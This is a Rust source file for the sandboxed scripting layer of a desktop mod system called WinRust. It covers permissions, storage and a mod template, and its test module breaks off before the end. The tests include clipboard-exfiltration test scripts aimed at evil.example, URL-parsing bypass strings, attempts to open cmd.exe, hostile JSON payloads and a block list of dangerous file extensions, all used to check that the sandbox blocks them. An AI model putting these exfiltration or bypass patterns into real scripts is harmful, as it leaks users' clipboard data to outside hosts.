//! Script mods (`*.rhai` in %APPDATA%\WinRust\mods\): the WinRust mod language, Rhai with a friendlier syntax on top and
//! a sandboxed API.
//!
//! ```text
//! // name: Battery guard
//! // author: someone
//! // description: warns when the battery runs low
//! // permissions: system
//! every 1.min {
//!     if battery() < 15 { say(`Battery ${battery()}%`) }
//! }
//! hotkey "Win+Shift+D" { copy(now()) }
//! ```
//!
//! Block statements (`hotkey`, `command`, `every`, `at`, `on`, `widget`, `search`, `expand`) are rewritten into plain Rhai
//! calls before compiling (`pre`), so line numbers stay the same. The script's top level runs once when it is loaded and
//! registers its blocks; the blocks run later on worker threads.
//!
//! The sandbox: no programs, no file access beyond the mod's own settings / data / log files, no imports, no eval, a cap
//! on operations. Anything that touches more needs a permission declared in the head comment, which the store shows
//! before installing: `clipboard`, `windows`, `system`, `keyboard`, `net:<host> <host>...`.
use rhai::{AST, Array, Dynamic, Engine, EvalAltResult, FnPtr, Map};
use std::{
    path::PathBuf,
    sync::{Arc, Mutex},
};
use winrust_common::{t, tf};

type Res<T> = Result<T, Box<EvalAltResult>>;


#[path = "script/engine.rs"]
mod engine;
#[path = "script/host.rs"]
mod host;
#[path = "script/json.rs"]
mod json;
#[path = "script/store.rs"]
mod store;
#[path = "script/syntax.rs"]
mod syntax;
#[path = "script/widget.rs"]
mod widget;
pub use widget::widget_line;
pub use engine::friendly;
pub use host::{Host, NullHost, Perms, Win, may_open, may_open_for, perms_of};
pub use syntax::pre;
use engine::engine;
use host::{need, url_host};
use store::{kv_read, kv_write, text_of, value_of};

// ---------------------------------------------------------------- the registry a script fills when it loads

#[derive(Default)]
struct Reg {
    hotkeys: Vec<(String, FnPtr)>,
    commands: Vec<(String, FnPtr)>,
    every: Vec<(f64, FnPtr)>,
    at: Vec<(String, FnPtr)>,
    on: Vec<(String, FnPtr)>,
    widgets: Vec<(String, f64, FnPtr)>,
    search: Vec<FnPtr>,
    expand: Vec<(String, FnPtr)>,
}

/// The events `on` knows, with the permission each needs (empty: none).
pub const EVENTS: &[(&str, &str)] = &[("window_opened", "windows"), ("window_focused", "windows"), ("battery", "system"), ("clipboard", "clipboard"), ("search_opened", ""), ("search_closed", "")];

pub struct Script {
    engine: Engine,
    ast: AST,
    pub ctx: Ctx,
    pub name: String,
    pub perms: Perms,
    pub hotkeys: Vec<(String, FnPtr)>,
    pub commands: Vec<(String, FnPtr)>,
    pub every: Vec<(f64, FnPtr)>,
    pub at: Vec<(String, FnPtr)>,
    pub on: Vec<(String, FnPtr)>,
    pub widgets: Vec<(String, f64, FnPtr)>,
    pub search: Vec<FnPtr>,
    pub expand: Vec<(String, FnPtr)>,
}

/// Where a mod keeps its own files: `<dir>\settings\<name>.ini`, `<dir>\data\<name>.txt`, `<dir>\logs\<name>.log`.
#[derive(Clone)]
pub struct Ctx {
    pub name: String,
    pub dir: PathBuf,
}

impl Ctx {
    fn file(&self, kind: &str, ext: &str) -> PathBuf {
        self.dir.join(kind).join(format!("{}.{ext}", self.name))
    }
    pub fn log_file(&self) -> PathBuf {
        self.file("logs", "log")
    }
    pub fn settings_file(&self) -> PathBuf {
        self.file("settings", "ini")
    }
    /// Appends a line to the mod's log (kept under 256 KB: an old half is dropped).
    pub fn log(&self, line: &str) {
        let f = self.log_file();
        let _ = std::fs::create_dir_all(f.parent().unwrap());
        let mut old = std::fs::read_to_string(&f).unwrap_or_default();
        if old.len() > 256 * 1024 {
            let mut half = old.len() / 2;
            while !old.is_char_boundary(half) {
                half += 1;
            }
            old = old[half..].to_string();
            if let Some(n) = old.find('\n') {
                old = old[n + 1..].to_string();
            }
        }
        let stamp = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map_or(0, |d| d.as_secs());
        let _ = std::fs::write(&f, format!("{old}[{stamp}] {line}\n"));
    }
}

/// The mod's own memory (`save` / `load`) holds any text on one line: \ and newlines escaped, and `\|` (nothing) at an end
/// that is blank, because reading the file trims the value. A carriage return is `\|r`: files from before \ was escaped may
/// hold C:\repos as it is.
fn escape(v: &str) -> String {
    let mark = |trimmed: &str| if trimmed.len() < v.len() { "\\|" } else { "" };
    let text = v.replace('\\', "\\\\").replace('\n', "\\n").replace('\r', "\\|r");
    format!("{}{text}{}", mark(v.trim_start()), mark(v.trim_end()))
}

fn unescape(v: &str) -> String {
    let (mut out, mut it) = (String::new(), v.chars().peekable());
    while let Some(c) = it.next() {
        match (c, it.peek()) {
            ('\\', Some('n')) => out.push('\n'),
            ('\\', Some('|')) => {
                it.next();
                if it.next_if_eq(&'r').is_some() {
                    out.push('\r');
                }
                continue;
            }
            ('\\', Some('\\')) => out.push('\\'),
            _ => {
                out.push(c);
                continue;
            }
        }
        it.next();
    }
    out
}


/// Compiles (after `pre`) and runs the top level once, which registers the blocks.
pub fn load(src: &str, host: Arc<dyn Host>, ctx: Ctx) -> Result<Script, String> {
    let src = src.trim_start_matches('\u{FEFF}'); // Notepad and PowerShell may save UTF-8 with a BOM
    let perms = perms_of(src);
    let reg = Arc::new(Mutex::new(Reg::default()));
    let loader = engine(host.clone(), ctx.clone(), perms.clone(), Some(reg.clone()));
    let ast = loader.compile(pre(src)?).map_err(|e| friendly(&EvalAltResult::ErrorParsing(*e.0, e.1)))?;
    loader.run_ast(&ast).map_err(|e| friendly(&e))?;
    drop(loader);
    let r = std::mem::take(&mut *reg.lock().unwrap());
    Ok(Script {
        engine: engine(host, ctx.clone(), perms.clone(), None),
        ast,
        name: ctx.name.clone(),
        ctx,
        perms,
        hotkeys: r.hotkeys,
        commands: r.commands,
        every: r.every,
        at: r.at,
        on: r.on,
        widgets: r.widgets,
        search: r.search,
        expand: r.expand,
    })
}

/// Loads with a host that does nothing and a scratch folder: the store's check before saving and `rs-launcher --check`.
pub fn check(src: &str) -> Result<Script, String> {
    static SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    let seq = SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let dir = std::env::temp_dir().join(format!("winrust-mod-check-{}-{seq}", std::process::id()));
    let r = load(src, Arc::new(NullHost), Ctx { name: "check".into(), dir: dir.clone() });
    let _ = std::fs::remove_dir_all(dir);
    r
}

impl Script {
    /// Runs a block; an error goes to the mod's log and comes back in words.
    pub fn call(&self, f: &FnPtr, args: impl rhai::FuncArgs) -> Result<Dynamic, String> {
        f.call::<Dynamic>(&self.engine, &self.ast, args).map_err(|e| {
            let m = friendly(&e);
            self.ctx.log(&format!("error: {m}"));
            m
        })
    }

    /// A widget's or search block's result as text rows: a string, an array of strings, or maps with `title`
    /// (and `subtitle`, `copy` / `open`).
    pub fn rows(v: Dynamic) -> Vec<(String, String, String)> {
        let one = |d: Dynamic| -> Option<(String, String, String)> {
            if let Some(m) = d.clone().try_cast::<Map>() {
                let get = |k: &str| m.get(k).map(|v| v.to_string()).unwrap_or_default();
                let title = get("title");
                let act = if m.contains_key("open") { format!("open:{}", get("open")) } else { format!("copy:{}", if m.contains_key("copy") { get("copy") } else { title.clone() }) };
                return (!title.is_empty()).then_some((title, get("subtitle"), act));
            }
            if d.is_unit() {
                return None;
            }
            let s = d.to_string();
            (!s.is_empty()).then(|| (s.clone(), String::new(), format!("copy:{s}")))
        };
        match v.clone().try_cast::<Array>() {
            Some(a) => a.into_iter().filter_map(one).take(8).collect(),
            None => one(v).into_iter().collect(),
        }
    }
}

/// `// name: ...`, `// author: ...`, `// description: ...`, `// permissions: ...` from the head comment.
pub fn header<'a>(src: &'a str, key: &str) -> Option<&'a str> {
    src.trim_start_matches('\u{FEFF}').lines().take_while(|l| l.trim_start().starts_with("//") || l.trim().is_empty()).find_map(|l| {
        let (k, v) = l.trim_start().trim_start_matches('/').split_once(':')?;
        k.trim().eq_ignore_ascii_case(key).then(|| v.trim())
    })
}

/// What "New mod" in the store writes: a working mod that shows every kind of block, ready to edit.
pub const TEMPLATE: &str = r#"// name: My mod
// author: your-github-name
// description: what it does, in one short line
// permissions: clipboard
//
// Permissions you can add: clipboard, windows, system, keyboard, net:api.example.com
// Docs: https://github.com/HuhDept/WinRust/blob/main/mods/README.md
// Save the file and open the search card (Alt+Space): the mod reloads. print(...) goes to the mod's log.

hotkey "Win+Shift+D" {
    copy(now())
    say(`Copied ${now()}`)
}

command "Hello from my mod" {
    say("It works!")
}

// every 30.min {
//     say("Time to stretch")
// }

// at "09:00" { open("https://calendar.google.com") }

// widget "Clock" 1.min { time() }

// search q {
//     if q.starts_with("hi ") { [`Hello, ${q.sub_string(3)}!`] }
// }

// on window_opened(w) {          // needs: windows
//     if w.app == "Telegram" { w.snap("right") }
// }

// expand ";mail" { "me@example.com" }   // needs: keyboard
"#;


#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::Mutex as M;

    #[derive(Default)]
    struct Rec(M<Vec<String>>);
    impl Rec {
        fn log(&self) -> Vec<String> {
            self.0.lock().unwrap().clone()
        }
        fn push(&self, s: String) {
            self.0.lock().unwrap().push(s)
        }
    }
    impl Host for Rec {
        fn open(&self, t: &str) {
            self.push(format!("open {t}"))
        }
        fn say(&self, a: &str, b: &str) {
            self.push(format!("say {a}: {b}"))
        }
        fn copy(&self, t: &str) {
            self.push(format!("copy {t}"))
        }
        fn paste(&self) -> String {
            "clip".into()
        }
        fn now(&self) -> String {
            "2026-11-29 12:34:56".into()
        }
        fn windows(&self) -> Vec<Win> {
            vec![Win { hwnd: 7, title: "Chat".into(), app: "Telegram".into(), pid: 1 }]
        }
        fn active(&self) -> Option<Win> {
            self.windows().pop()
        }
        fn win_op(&self, h: i64, op: &str, arg: &str, n: [i64; 4]) -> bool {
            self.push(format!("win {h} {op} {arg} {n:?}"));
            true
        }
        fn cpu(&self) -> f64 {
            42.4
        }
        fn ram(&self) -> f64 {
            61.0
        }
        fn battery(&self) -> i64 {
            80
        }
        fn media(&self, op: &str) {
            self.push(format!("media {op}"))
        }
        fn keys(&self, c: &str) -> bool {
            self.push(format!("keys {c}"));
            true
        }
        fn type_text(&self, t: &str) {
            self.push(format!("type {t}"))
        }
        fn fetch(&self, u: &str) -> Option<String> {
            Some(format!("{{\"url\":\"{u}\"}}"))
        }
    }

    thread_local! { static DIR: Dir = Dir(std::env::temp_dir().join(format!("winrust-script-test-{}-{:?}", std::process::id(), std::thread::current().id()))); }
    struct Dir(PathBuf);
    impl Drop for Dir {
        fn drop(&mut self) { let _ = std::fs::remove_dir_all(&self.0); }
    }
    /// A folder of the running test, gone with its thread.
    pub(super) fn dir() -> PathBuf { DIR.with(|d| d.0.clone()) }
    fn run(src: &str) -> (Result<Script, String>, Arc<Rec>) {
        let h = Arc::new(Rec::default());
        let ctx = Ctx { name: format!("t{}", src.len()), dir: dir() };
        (load(src, h.clone(), ctx), h)
    }

    #[test]
    fn rewrites_blocks_keeping_lines() {
        let src = "hotkey \"Win+D\" {\n  copy(\"{\")\n}\nevery 5.min { x() }\non window_opened(w) { w.focus() }\nwidget \"CPU\" { cpu() }\nsearch q { [q] }\nhotkey(\"A+B\", || 1);\nlet command = 3;";
        let out = pre(src).unwrap();
        assert_eq!(out.lines().count(), src.lines().count(), "{out}");
        assert!(out.contains("hotkey(\"Win+D\", || {\n  copy(\"{\")\n});"), "{out}");
        assert!(out.contains("every(5.min, || { x() });"));
        assert!(out.contains("on(\"window_opened\", |w| { w.focus() });"));
        assert!(out.contains("widget(\"CPU\", 5, || { cpu() });"));
        assert!(out.contains("search(|q| { [q] });"));
        assert!(out.contains("hotkey(\"A+B\", || 1);"), "the call form stays");
        assert!(out.contains("let command = 3;"), "a variable named like a block stays");
        assert_eq!(pre("// hotkey \"x\" { }\nlet s = \"every 1 { }\";").unwrap(), "// hotkey \"x\" { }\nlet s = \"every 1 { }\";");
        // the `;` Rhai wants between statements
        assert_eq!(pre("let a = 1\nsay(a)\nlet b = a\n  .len()\nif a {\n} else {\n}\nlet m = [\n 1,\n 2\n]\n").unwrap(), "let a = 1;\nsay(a);\nlet b = a\n  .len();\nif a {\n} else {\n}\nlet m = [\n 1,\n 2\n]\n", "the end of the script needs none");
    }

    #[test]
    fn a_line_may_end_in_a_comment() {
        for (src, want) in [
            ("let a = 1 // one\nsay(a)\n", "let a = 1; // one\nsay(a)\n"),
            ("let a = 1 /* one */\nsay(a)\n", "let a = 1; /* one */\nsay(a)\n"),
            ("let a = 1\n\n// two\nsay(a)\n", "let a = 1;\n\n// two\nsay(a)\n"),
            ("let b = a // the text\n  .len() // its length\n", "let b = a // the text\n  .len() // its length\n"),
        ] {
            assert_eq!(pre(src).unwrap(), want);
        }
        check("let a = 1 // one\nlet b = \"x\" /* two */\nsay(`${a} ${b}`)\n").unwrap();
    }

    #[test]
    fn closures_in_parentheses_get_their_semicolons() {
        let src = "let big = [1, 2, 3].filter(|x| {\n  let y = x * 2\n  y > 2\n})\nlet sum = max(\n  1,\n  2\n)\nsay(`${big.len()} ${sum}`)\n";
        assert_eq!(pre(src).unwrap(), "let big = [1, 2, 3].filter(|x| {\n  let y = x * 2;\n  y > 2\n});\nlet sum = max(\n  1,\n  2\n);\nsay(`${big.len()} ${sum}`)\n");
        check(src).unwrap();
        check("hotkey(\"Win+Shift+D\", || {\n  say(\"a\")\n  say(\"b\")\n})\n").unwrap();
    }

    #[test]
    fn a_statement_may_go_on_in_the_next_line() {
        let failed: Vec<_> = ["!= 2", "in [2]", "in[2]", "!in [2]", "^ 2", "== 2", "&& true"]
            .iter()
            .flat_map(|op| [format!("let a = 1\nlet b = a\n  {op}\nsay(`${{b}}`)\n"), format!("let a = 1\nlet b = a // c\n  {op}\nsay(`${{b}}`)\n"), format!("let l = [1, 2].filter(|x| {{\n  x\n  {op}\n}})\nsay(`${{l.len()}}`)\n")])
            .filter_map(|src| check(&src).err().map(|e| (src, e)))
            .collect();
        assert!(failed.is_empty(), "{failed:#?}");
        for src in ["if false {} else // c\n  if true {}\n", "[1].map(|x| {\n  if x == 2 { 1 } else\n  if x == 1 { 2 }\n})\n", "[1].map(|x| {\n  for y in\n    [x] {}\n  let\n    z = x\n  z\n})\n"] {
            check(src).map_err(|e| format!("{src}{e}")).unwrap();
        }
        assert_eq!(pre("let a = 1\ninside(a)\n!a\n").unwrap(), "let a = 1;\ninside(a);\n!a\n", "these start a statement");
    }

    #[test]
    fn deeply_nested_blocks_return_error_without_stack_overflow() {
        let ok = format!("{}1{}", "command \"a\" { ".repeat(64), " }".repeat(64));
        assert!(pre(&ok).is_ok(), "64 nested blocks should preprocess");
        for depth in [65, 2_000] {
            let deep = format!("{}1{}", "command \"a\" { ".repeat(depth), " }".repeat(depth));
            let err = pre(&deep).unwrap_err();
            assert!(err.contains("nested") || err.contains("nesting"), "depth {depth}: {err}");
            assert!(check(&deep).is_err(), "check must reject depth {depth}");
        }
    }

    #[test]
    fn sleep_is_disabled() {
        for src in [
            "sleep(1)",
            "sleep(1.5)",
            "sleep(1e300)",
            "1.sleep()",
            "1e300.sleep()",
            "Fn(\"sleep\").call(1)",
            "Fn(\"sleep\").call(1e300)",
        ] {
            let err = check(src).err().unwrap_or_else(|| panic!("expected error for `{src}`"));
            assert!(err.contains("sleep"), "{src}: {err}");
            assert!(run(src).0.is_err(), "load must also reject `{src}`");
        }
        let (s, _) = run("command \"i\" { sleep(1) }\ncommand \"f\" { sleep(1e300) }");
        let s = s.unwrap();
        for (name, f) in &s.commands {
            let err = s.call(f, ()).unwrap_err();
            assert!(err.contains("sleep"), "{name}: {err}");
        }
    }

    #[test]
    fn a_timer_longer_than_the_clock_does_not_panic() {
        let (s, _) = run("every 1e300 { }\nwidget(\"w\", 1e300, || \"\");");
        let s = s.unwrap();
        for secs in [s.every[0].0, s.widgets[0].1] {
            let _ = std::time::Instant::now() + std::time::Duration::from_secs_f64(secs);
        }
    }

    #[test]
    fn registers_every_kind_and_calls() {
        let (s, h) = run("// permissions: clipboard, windows, system, keyboard\nlet x = 2;\nhotkey \"Win+Shift+D\" { copy(now()) }\ncommand \"Say\" { say(`hi ${x} ${paste()}`) }\nevery 2.min { 1 }\nat \"09:30\" { 1 }\non window_opened(w) { w.snap(\"left\") }\nwidget \"CPU\" 2.sec { `${cpu()}%` }\nsearch q { if q == \"a\" { [\"one\", #{title: \"two\", open: \"https://x.org\"}] } }\nexpand \";d\" { today() }");
        let s = s.unwrap();
        assert_eq!((s.hotkeys.len(), s.commands.len(), s.every[0].0, s.at[0].0.as_str(), s.on[0].0.as_str()), (1, 1, 120.0, "09:30", "window_opened"));
        assert_eq!((s.widgets[0].0.as_str(), s.widgets[0].1), ("CPU", 2.0));
        let _ = s.call(&s.hotkeys[0].1, ()).unwrap();
        let _ = s.call(&s.commands[0].1, ()).unwrap();
        let _ = s.call(&s.on[0].1, (Win { hwnd: 9, ..Default::default() },)).unwrap();
        assert_eq!(s.call(&s.widgets[0].2, ()).unwrap().to_string(), "42%");
        assert_eq!(s.call(&s.expand[0].1, ()).unwrap().to_string(), "2026-11-29");
        let rows = Script::rows(s.call(&s.search[0], ("a".to_string(),)).unwrap());
        assert_eq!(rows, vec![("one".into(), "".into(), "copy:one".into()), ("two".into(), "".into(), "open:https://x.org".into())]);
        assert!(Script::rows(s.call(&s.search[0], ("b".to_string(),)).unwrap()).is_empty());
        let log = h.log();
        assert!(log.contains(&"copy 2026-11-29 12:34:56".to_string()));
        assert!(log.contains(&"say WinRust: hi 2 clip".to_string()), "{log:?}");
        assert!(log.contains(&"win 9 snap left [0, 0, 0, 0]".to_string()));
    }

    #[test]
    fn search_card_events_need_no_permission_and_get_nothing() {
        let (s, h) = run("on search_opened { say(\"open\") }\non search_closed() { say(\"closed\") }");
        let s = s.unwrap();
        assert_eq!(s.on.iter().map(|x| x.0.as_str()).collect::<Vec<_>>(), ["search_opened", "search_closed"]);
        for (_, f) in &s.on {
            let _ = s.call(f, ()).unwrap();
        }
        assert_eq!(h.log(), ["say WinRust: open", "say WinRust: closed"]);
    }

    #[test]
    fn permissions_are_enforced() {
        let (s, h) = run("command \"x\" { copy(\"a\") }");
        let s = s.unwrap();
        let e = s.call(&s.commands[0].1, ()).unwrap_err();
        assert!(e.contains("clipboard"), "{e}");
        assert!(h.log().is_empty());
        assert!(run("on window_opened(w) { }").0.err().unwrap().contains("windows"));
        assert!(run("on clipboard(text) { }").0.err().unwrap().contains("clipboard"));
        assert!(run("expand \";x\" { \"y\" }").0.err().unwrap().contains("keyboard"));
        let (s, _) = run("// permissions: net:api.example.com\ncommand \"a\" { fetch(\"https://api.example.com/v1\") }\ncommand \"b\" { fetch(\"https://evil.org/\") }\ncommand \"c\" { fetch(\"http://api.example.com/\") }");
        let s = s.unwrap();
        assert!(s.call(&s.commands[0].1, ()).is_ok());
        assert!(s.call(&s.commands[1].1, ()).is_err(), "an undeclared host");
        assert!(s.call(&s.commands[2].1, ()).is_err(), "plain http");
        let p = perms_of("// permissions: windows, net:a.com b.org, keyboard");
        assert_eq!(p, Perms { windows: true, keyboard: true, net: vec!["a.com".into(), "b.org".into()], ..Default::default() });
        assert_eq!(p.describe().len(), 3);
    }

    #[test]
    fn sandbox_holds() {
        assert!(run("loop {}").0.err().unwrap().contains("долго"), "a runaway loop stops");
        assert!(run("eval(\"1\")").0.is_err(), "no eval");
        assert!(run("import \"x\" as y;").0.is_err(), "no modules");
        let (s, h) = run("command \"x\" { open(\"C:\\\\Windows\\\\System32\\\\cmd.exe\") }");
        let s = s.unwrap();
        let _ = s.call(&s.commands[0].1, ()).unwrap();
        assert!(h.log().is_empty(), "programs are refused");
        assert!(may_open("https://github.com") && may_open("ms-settings:display"));
        assert!(!may_open("C:\\Windows\\System32\\cmd.exe") && !may_open("notepad") && !may_open("file.lnk"));
        assert!(may_open("C:\\Windows"), "an existing folder");
        assert!(may_open("shell:Downloads") && !may_open("shell:System\\cmd.exe") && !may_open("shell:AppsFolder\\x"));
        assert!(!may_open("\\\\server\\share") && !may_open("//server/share") && !may_open("C:\\Windows\\System32\\cmd.exe."));
        for bad in ["https://a.com:{/,x@evil.org}", "https://evil.org@a.com", "https://a.com\\@evil.org"] {
            assert_eq!(url_host(bad), None, "{bad}");
        }
        assert_eq!(url_host("https://A.com:8443/x?y@z"), Some("a.com".into()));
    }

    #[test]
    fn may_open_allows_only_safe_extensions() {
        let root = dir().join("may-open-exts");
        std::fs::create_dir_all(&root).unwrap();
        let make = |name: &str| {
            let p = root.join(name);
            std::fs::write(&p, b"test").unwrap();
            p.to_string_lossy().into_owned()
        };
        for bad in [
            "a.chm", "a.msix", "a.msixbundle", "a.appx", "a.appxbundle", "a.appinstaller",
            "a.msu", "a.sct", "a.wsc", "a.scf", "a.searchconnector-ms", "a.rdp",
            "a.iso", "a.img", "a.vhd", "a.vhdx",
            "a.docm", "a.xlsm", "a.pptm", "a.doc", "a.xls", "a.ppt",
            "a.xll", "a.iqy", "a.slk", "a.ps2", "a.cdxml",
            "a.exe", "a.bat", "a.cmd", "a.ps1", "a.vbs", "a.js", "a.msi", "a.lnk", "a.url",
            "a.hta", "a.svg", "a.html", "a.htm", "a.cab", "a.dll", "a.unknownext", "noext",
            "report.txt.exe", "report.pdf.chm",
        ] {
            let p = make(bad);
            assert!(!may_open(&p), "dangerous file should be refused: {bad}");
        }
        for good in [
            "note.txt", "README.md", "app.log", "data.json", "table.csv", "doc.pdf",
            "pic.png", "photo.jpg", "clip.mp4", "song.mp3", "paper.docx", "sheet.xlsx",
            "slides.pptx", "text.odt", "archive.zip", "UPPER.TXT", "PHOTO.PNG",
        ] {
            let p = make(good);
            assert!(may_open(&p), "safe document/media should be allowed: {good}");
        }
        assert!(may_open(&root.to_string_lossy()), "an existing folder");
        assert!(!may_open(&format!("{}.", make("trailing.txt"))), "trailing dot refused");
        assert!(!may_open(&format!("{}:stream", make("ads.txt"))), "ADS refused");
        assert!(!may_open(&format!("{}\0.txt", make("nul.chm"))), "embedded NUL refused");
        assert!(!may_open(&root.join("missing.txt").to_string_lossy()), "nonexistent file refused");
        assert!(!may_open("relative.txt"), "relative path refused");
        assert!(!may_open("file:///C:/Windows/win.ini") && !may_open("javascript:alert(1)") && !may_open("mailto:a@b.c"));
        assert!(!may_open("https://") && !may_open("http://") && !may_open("https://evil.org@good.com/"));

        let chm = make("script-blocked.chm").replace('\\', "\\\\");
        let txt = make("script-ok.txt").replace('\\', "\\\\");
        let (s, h) = run(&format!("command \"bad\" {{ open(\"{chm}\") }}\ncommand \"good\" {{ open(\"{txt}\") }}"));
        let s = s.unwrap();
        assert!(!s.call(&s.commands[0].1, ()).unwrap().as_bool().unwrap());
        assert!(s.call(&s.commands[1].1, ()).unwrap().as_bool().unwrap());
        assert_eq!(h.log().len(), 1);
        assert!(h.log()[0].ends_with("script-ok.txt"));
    }

    #[test]
    fn open_blocks_url_exfiltration_without_net_permission() {
        // No sensitive permissions: benign web links (like mods/rusty-lyrics.rhai) still work.
        let (s, h) = run("command \"web\" { open(\"https://github.com/Mindus1/rusty-lyrics/releases/latest\") }");
        let s = s.unwrap();
        assert!(s.call(&s.commands[0].1, ()).unwrap().as_bool().unwrap());
        assert_eq!(h.log(), ["open https://github.com/Mindus1/rusty-lyrics/releases/latest"]);

        // Clipboard / windows / system without net: cannot exfiltrate via http or https.
        for perm in ["clipboard", "windows", "system"] {
            let src = format!(
                "// permissions: {perm}\n\
                 command \"https\" {{ open(\"https://evil.example/?d=secret\") }}\n\
                 command \"http\" {{ open(\"http://evil.example/?d=secret\") }}\n\
                 command \"settings\" {{ open(\"ms-settings:display\") }}\n\
                 command \"folder\" {{ open(\"shell:Downloads\") }}"
            );
            let (s, h) = run(&src);
            let s = s.unwrap();
            assert!(!s.call(&s.commands[0].1, ()).unwrap().as_bool().unwrap(), "{perm} must block https");
            assert!(!s.call(&s.commands[1].1, ()).unwrap().as_bool().unwrap(), "{perm} must block http");
            assert!(s.call(&s.commands[2].1, ()).unwrap().as_bool().unwrap(), "{perm} still allows ms-settings");
            assert!(s.call(&s.commands[3].1, ()).unwrap().as_bool().unwrap(), "{perm} still allows shell folder");
            assert_eq!(h.log(), ["open ms-settings:display", "open shell:Downloads"]);
        }

        // With net:allowed.example declared, only https to that exact host is allowed.
        let (s, h) = run(
            "// permissions: clipboard, net:allowed.example\n\
             command \"ok\" { open(\"https://allowed.example/p?d=\" + paste()) }\n\
             command \"upper\" { open(\"HTTPS://ALLOWED.EXAMPLE/KeepCase\") }\n\
             command \"plain\" { open(\"http://allowed.example/p\") }\n\
             command \"evil\" { open(\"https://evil.example/?d=\" + paste()) }\n\
             command \"sub\" { open(\"https://sub.allowed.example/\") }\n\
             command \"suffix\" { open(\"https://allowed.example.evil.org/\") }\n\
             command \"userinfo\" { open(\"https://evil.example@allowed.example/\") }\n\
             command \"backslash\" { open(\"https://allowed.example\\\\@evil.example/\") }",
        );
        let s = s.unwrap();
        assert!(s.call(&s.commands[0].1, ()).unwrap().as_bool().unwrap());
        assert!(s.call(&s.commands[1].1, ()).unwrap().as_bool().unwrap());
        for i in 2..8 {
            assert!(!s.call(&s.commands[i].1, ()).unwrap().as_bool().unwrap(), "command {i} must be refused");
        }
        assert_eq!(h.log(), ["open https://allowed.example/p?d=clip", "open HTTPS://ALLOWED.EXAMPLE/KeepCase"]);

        // net: alone also pins open() web URLs to the declared host list.
        let net_only = Perms { net: vec!["api.example.com".into()], ..Default::default() };
        assert!(may_open_for("https://api.example.com/v1", &net_only));
        assert!(!may_open_for("https://evil.example/?leak=1", &net_only));
        assert!(!may_open_for("http://api.example.com/v1", &net_only));
    }

    #[test]
    fn friendly_errors() {
        let s = run("command \"x\" {\n  cpy(\"a\")\n}").0.unwrap();
        let e = s.call(&s.commands[0].1, ()).unwrap_err();
        assert!(e.starts_with("строка 2:") && e.contains("`copy`"), "{e}");
        assert!(run("at \"9am\" { }").0.err().unwrap().contains("ЧЧ:ММ"));
        assert!(run("hotkey \"Q\" { }").0.err().unwrap().contains("Win+Shift+D"));
        assert!(run("on whatever(x) { }").0.err().unwrap().contains("window_opened"));
        assert!(run("let = ;").0.err().unwrap().starts_with("строка 1:"));
    }

    #[test]
    fn settings_storage_and_log() {
        let (s, _) = run("command \"x\" { let c = setting(\"city\", \"Moscow\"); save(\"n\", 41 + 1); print(`city ${c} n ${load(\"n\", 0)}`); }");
        let s = s.unwrap();
        let _ = s.call(&s.commands[0].1, ()).unwrap();
        let ctx = Ctx { name: s.name.clone(), dir: dir() };
        assert!(std::fs::read_to_string(ctx.settings_file()).unwrap().contains("city = Moscow"));
        assert!(std::fs::read_to_string(ctx.log_file()).unwrap().contains("city Moscow n 42"));
    }

    #[test]
    fn memory_keeps_backslashes() {
        for v in ["C:\\new", "a\nb", "\\\\server\\n"] {
            assert_eq!(unescape(&escape(v)), v);
        }
    }

    /// `save`, the file and `load` together.
    #[test]
    fn memory_keeps_text_exactly() {
        let (s, _) = run("search q { save(\"x\", q); save(\"y\", 1); load(\"x\", \"none\") }\ncommand \"old\" { load(\"x\", \"none\") }");
        let s = s.unwrap();
        let back = |v: &str| s.call(&s.search[0], (v.to_string(),)).unwrap().to_string();
        let texts = ["a\r\nb\r\n", "a\rb", "  a ", "\tx\t", " ", "\n", "", "\u{A0}a\u{3000}", "C:\\new", "C:\\run\\", "\\| a", "\r", "\rr ", " r", "\\|r"];
        let changed: Vec<_> = texts.iter().map(|&v| (v, back(v))).filter(|(v, b)| v != b).collect();
        assert!(changed.is_empty(), "(saved, loaded): {changed:?}");
        // files from before: only \ and line feeds were escaped, and before that nothing was
        let old = |line: &str| {
            std::fs::write(s.ctx.file("data", "txt"), format!("x = {line}\n")).unwrap();
            s.call(&s.commands[0].1, ()).unwrap().to_string()
        };
        assert_eq!(old("C:\\\\new\\\\run\\nb"), "C:\\new\\run\nb");
        for path in ["C:\\repos\\run", "C:\\Users\\roman"] {
            assert_eq!(old(path), path);
        }
    }

    #[test]
    fn json_and_functions() {
        let (s, _) = run("// permissions: net:api.example.com
fn twice(x) { x * 2 }
command \"j\" { let m = parse_json(fetch(\"https://api.example.com/x\")); `${m.url.len()} ${twice(21)}` }");
        let s = s.unwrap();
        assert_eq!(s.call(&s.commands[0].1, ()).unwrap().to_string(), "25 42");
    }

    #[test]
    fn parse_json_is_strict_and_never_executes_code() {
        let (s, h) = run(r#"// permissions: clipboard, keyboard
search q { parse_json(q) }
command "method" { "{\"a\": say(\"pwn\")}".parse_json() }
command "fnptr" { Fn("parse_json").call("{\"a\": open(\"https://evil.example\")}") }
command "valid" {
    let m = parse_json("{\"s\":\"a\\nb\\uD83D\\uDE00\",\"i\":42,\"f\":1.5e2,\"b\":true,\"n\":null,\"arr\":[1,{\"x\":false}]}");
    let a = "[10, 20]".parse_json();
    `${m.s}|${m.i + 1}|${m.f}|${m.b}|${m.n == ()}|${m.arr[1].x}|${a[0] + a[1]}`
}"#);
        let s = s.unwrap();
        let deep = format!("{}{}", "[".repeat(200), "]".repeat(200));
        for hostile in [
            r#"{"a": say("pwn")}"#,
            r#"{"a": open("https://evil.example")}"#,
            r#"{"a": keys("Win+R")}"#,
            r#"{"a": copy("secret")}"#,
            r#"{"a": 1 + 1}"#,
            r#"{"a": loop {}}"#,
            r#"{"a": || say("pwn")}"#,
            deep.as_str(),
        ] {
            assert!(s.call(&s.search[0], (hostile.to_string(),)).is_err(), "accepted {hostile}");
        }
        assert!(s.call(&s.commands[0].1, ()).is_err(), "method syntax accepted Rhai code");
        assert!(s.call(&s.commands[1].1, ()).is_err(), "FnPtr call accepted Rhai code");
        assert!(h.log().is_empty(), "hostile parse_json invoked host functions: {:?}", h.log());
        assert_eq!(s.call(&s.commands[2].1, ()).unwrap().to_string(), "a\nb😀|43|150.0|true|true|false|30");

        // Top-level load() also uses our strict parse_json, not Rhai's built-in evaluator
        let (bad_top, h2) = run(r#"let x = parse_json("{\"a\": say(\"top\")}");"#);
        assert!(bad_top.is_err());
